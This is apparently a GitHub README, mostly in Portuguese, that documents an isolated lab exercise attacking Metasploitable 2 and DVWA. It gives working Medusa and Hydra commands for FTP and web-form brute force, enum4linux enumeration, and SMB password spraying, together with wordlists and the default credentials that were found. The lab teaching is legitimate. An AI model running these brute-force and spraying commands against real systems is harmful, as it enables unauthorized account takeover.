# Força Bruta — Kali Linux + Medusa/Hydra
### Brute Force — Kali Linux + Medusa/Hydra

> **Aviso / Disclaimer:** Este projeto foi feito inteiramente em um laboratório isolado (rede host-only, sem acesso à internet), usando máquinas virtuais propositalmente vulneráveis (Metasploitable 2 e DVWA). Nenhum sistema real ou de terceiros foi atacado.
>
> This project was built entirely inside an isolated lab (host-only network, no internet access), using intentionally vulnerable virtual machines (Metasploitable 2 and DVWA). No real or third-party system was attacked.

---

## 🇧🇷 Versão em Português

### 🎯 Sobre o projeto

Esse repositório documenta uma simulação de ataques de força bruta em diferentes serviços (FTP, formulário web e SMB), usando o Kali Linux e principalmente a ferramenta **Medusa** (e, em um caso, o **Hydra** como alternativa). A ideia não era só "rodar o comando e ver se funciona", mas entender *por que* cada ataque funciona (ou não funciona) e quais seriam as formas de se defender disso.

Spoiler: nem tudo saiu de primeira. Tive um problema interessante no ataque ao DVWA (falso positivo por concorrência de threads) que acabou virando a parte mais rica da investigação.

### 🧠 Teoria rápida: o que é força bruta

Um ataque de força bruta é basicamente tentativa e erro automatizado: o atacante testa várias combinações de usuário/senha até achar uma que funcione. Existem algumas variações que valem entender:

- **Brute force clássico**: muitas senhas contra 1 usuário (ou poucos)
- **Dictionary attack**: usa uma lista de senhas comuns/vazadas em vez de combinações aleatórias
- **Password spraying**: poucas senhas contra MUITOS usuários — essa é a técnica usada na etapa SMB

O motivo do password spraying existir é inteligente: a maioria dos sistemas bloqueia a conta depois de N tentativas erradas **do mesmo usuário** (lockout). Se eu giro poucas senhas entre vários usuários diferentes, cada conta recebe só 1 ou 2 tentativas — fico abaixo do limite de bloqueio. É por isso que essa técnica é tão usada em ataques reais contra Active Directory.

### 🖥️ Ambiente e topologia de rede

| Máquina | Função | IP |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.102 |
| Metasploitable 2 | Alvo (vulnerável de propósito) | 192.168.56.101 |

As duas VMs foram configuradas no VirtualBox com **rede Host-Only**. Esse tipo de rede foi escolhi com um propósito: ela cria uma rede virtual que existe *só* entre o host e as VMs, sem rota pra internet. Isso é importante por dois motivos:

1. **Legal/ético**: atacar qualquer sistema sem autorização é crime. Precisava garantir que o ataque nunca saísse do meu laboratório.
2. **Segurança**: o Metasploitable 2 é vulnerável de propósito — se ficasse exposto à internet, seria comprometido em minutos por scanners automáticos.

Validação de conectividade (ping entre as VMs):
```bash
ping 192.168.56.101 -c 4
```
Resultado: 4 pacotes enviados, 4 recebidos, 0% de perda. Rede confirmada.

### 🔍 Reconhecimento inicial (nmap)

Antes de atacar qualquer coisa, foi rodado um scan de portas pra saber o que estava aberto no alvo:

```bash
nmap -sV 192.168.56.101
```

Resultado (resumido nas portas relevantes pro desafio):
```
21/tcp   open  ftp         vsftpd 2.3.4
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

📌 **Observação técnica:** essa versão específica do vsftpd (2.3.4) é famosa na comunidade de segurança por ter tido um **backdoor real** inserido no código-fonte oficial em 2011. Não explorei esse backdoor aqui (o foco era força bruta, não exploit), mas é um bom exemplo de por que rodar versões desatualizadas é perigoso.

📸 *Print: `images/nmap-scan.png`*

### 📁 Criando as wordlists

Wordlists pequenas e propositalmente simples, incluindo a credencial padrão conhecida da VM (`msfadmin`):

**users.txt**
```
msfadmin
admin
root
user
```

**passwords.txt**
```
msfadmin
123456
password
admin
toor
```

### 🔓 Ataque 1 — FTP (força bruta clássica)

FTP é um protocolo antigo que trafega usuário e senha **em texto puro**, sem criptografia. Isso facilita tanto o ataque automatizado (o fluxo de autenticação é simples: `USER` → `PASS` → resposta) quanto a captura via sniffing de rede.

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp
```

Resultado:
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Encontrou na primeira tentativa. Foi feita uma validação manual:
```bash
ftp 192.168.56.101
# login: msfadmin / senha: msfadmin → "230 Login successful."
```

📌 **O que isso mostra:** nenhuma das outras combinações (`admin`, `root`, `user` com as 5 senhas) funcionou — só `msfadmin:msfadmin` (usuário = senha, credencial padrão de fábrica nunca trocada). Isso é um problema de segurança real e extremamente comum: **credenciais padrão não alteradas após a instalação**.

📸 *Print: `images/ftp-medusa.png`*

### 🌐 Ataque 2 — DVWA (formulário web)

Essa foi a etapa mais interessante, pois nada funcionou de primeira — e entender o porquê foi valioso.

**Tentativa 1 — Medusa com sintaxe de formulário:**
```bash
medusa -h 192.168.56.101 -u admin -P passwords.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"
```

Resultado:
```
WARNING: Invalid method: FORM.
WARNING: Invalid method: DENY-SIGNAL.
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: msfadmin [SUCCESS]
```

Isso é um **falso positivo**. Descobri que o módulo `http` do Medusa não tem suporte às flags `FORM:` e `DENY-SIGNAL:` — essa sintaxe é, na verdade, do Hydra, não do Medusa. Como ele ignorou as flags que não reconheceu, assumiu sucesso na primeira tentativa sem validar nada de verdade.

**Lição:** Medusa é mais forte em protocolos padronizados (FTP, SSH, SMB). Pra formulário web customizado, o Hydra (módulo `http-post-form`) é uma ferramenta indicada.

**Tentativa 2 — trocando pro Hydra:**
```bash
hydra -l admin -P passwords.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^:Login failed" -V
```

Resultado: **todas as 5 senhas** apareceram como válidas. Estatisticamente impossível — só existe uma senha certa. Outro falso positivo.

**Investigando a causa raiz:**

Usei `curl` mantendo cookies de sessão pra ver exatamente o que o servidor retorna:

```bash
curl -c cookies.txt -b cookies.txt -d "username=admin&password=senhaerrada&Login=Login" http://192.168.56.101/dvwa/login.php -L
```
→ Resposta contém: `<div class="message">Login failed</div>`

```bash
curl -c cookies.txt -b cookies.txt -d "username=admin&password=password&Login=Login" http://192.168.56.101/dvwa/login.php -L
```
→ Resposta contém: `<div class="message">You have logged in as 'admin'</div>`

As strings estavam certas. Então o problema era outra coisa: **o Hydra estava rodando 5 threads simultâneas** (`-t 5`, padrão), e o DVWA usa cookie de sessão (`PHPSESSID`) pra controlar o estado de login. Múltiplas threads testando senhas diferentes ao mesmo tempo estavam disputando a mesma sessão — uma thread acabava lendo a resposta que era de outra.

**Correção — forçar execução sequencial:**
```bash
hydra -l admin -P passwords.txt -t 1 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -V
```

Resultado correto, enfim:
```
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

📌 **Resumo da investigação:** falso positivo → era causado por concorrência de threads sobre a mesma sessão de cookie → corrigi forçando `-t 1` (sequencial) → resultado único e correto: `admin:password`.

📸 *Print: `images/dvwa-ataque.png`*

### 🗂️ Ataque 3 — SMB: enumeração + password spraying

Antes de tentar qualquer senha, foi feita a enumeração do serviço SMB pra levantar informações sobre o alvo.

```bash
enum4linux 192.168.56.101
```

Os achados mais relevantes:

**1) Sessão nula (null session) habilitada:**
```
[+] Server 192.168.56.101 allows sessions using username '', password ''
```
Isso significa que dá pra se conectar ao servidor **sem nenhuma autenticação** e ainda assim listar usuários do sistema.

**2) Lista de usuários exposta** (resumo):
```
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin Name: msfadmin,,,      Desc: (null)
```
📌 Detalhe: contas de serviço do sistema (`games`, `bind`, etc.) têm `acb: 0x00000011`, enquanto contas de usuário real com login interativo (`user`, `msfadmin`) têm `acb: 0x00000010`. Isso foi utilizado pra filtrar quais usuários valia a pena testar, em vez de usar as ~34 contas inteiras.

**3) Política de senha fraquíssima:**
```
Password Complexity: Disabled
Minimum Password Length: 0
Account Lockout Threshold: None
```
Não existe bloqueio de conta após tentativas erradas, e não há exigência de complexidade. Isso é exatamente o que torna um ataque de password spraying **viável sem risco de ser bloqueado**.

📸 *Prints: `images/smb-enum-nullsession.png`, `images/smb-enum-users.png`, `images/smb-enum-password-policy.png`*

**Montando a wordlist de usuários reais (filtrados da enumeração):**
```
msfadmin
user
root
postgres
service
```

**Password spraying** (uma senha conhecida, vários usuários):
```bash
medusa -h 192.168.56.101 -U users_smb.txt -p "msfadmin" -M smbnt
```

Resultado:
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

Só `msfadmin` deu match — exatamente o comportamento esperado de um spraying bem-sucedido (1 senha certa entre vários usuários testados). E o detalhe `ADMIN$ - Access Allowed` mostra que essa conta tem acesso ao compartilhamento administrativo, o que numa rede real seria crítico.

📸 *Print: `images/smb-spray.png`*

### 📚 O que eu aprendi com esse desafio

- Força bruta não é só "rodar um comando pronto" — entender o protocolo por trás (FTP, HTTP, SMB) é o que permite diagnosticar quando algo dá errado.
- Ferramentas diferentes têm propósitos diferentes: o Medusa não é universal (não serve bem pra formulário web customizado), e saber trocar de ferramenta no meio do processo é parte do trabalho.
- Um resultado "bom demais" (como todas as senhas funcionando) é um sinal de alerta — vale sempre validar manualmente antes de confiar no resultado automatizado.
- Enumeração (reconhecimento) é tão importante quanto o ataque em si — foi a enumeração SMB que me disse quais usuários realmente valia a pena testar.

---

## 📂 Estrutura do repositório / Repository structure

```
projeto-forca-bruta-kali/
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── passwords.txt
│   └── users_smb.txt
└── images/
    ├── nmap-scan.png
    ├── ftp-medusa.png
    ├── dvwa-ataque.png
    ├── smb-enum-nullsession.png
    ├── smb-enum-users.png
    ├── smb-enum-password-policy.png
    └── smb-spray.png
```

## 🛠️ Ferramentas usadas / Tools used

- Kali Linux
- VirtualBox (rede Host-Only / Host-Only network)
- Metasploitable 2
- DVWA (Damn Vulnerable Web Application)
- Medusa
- Hydra
- Nmap
- Enum4linux
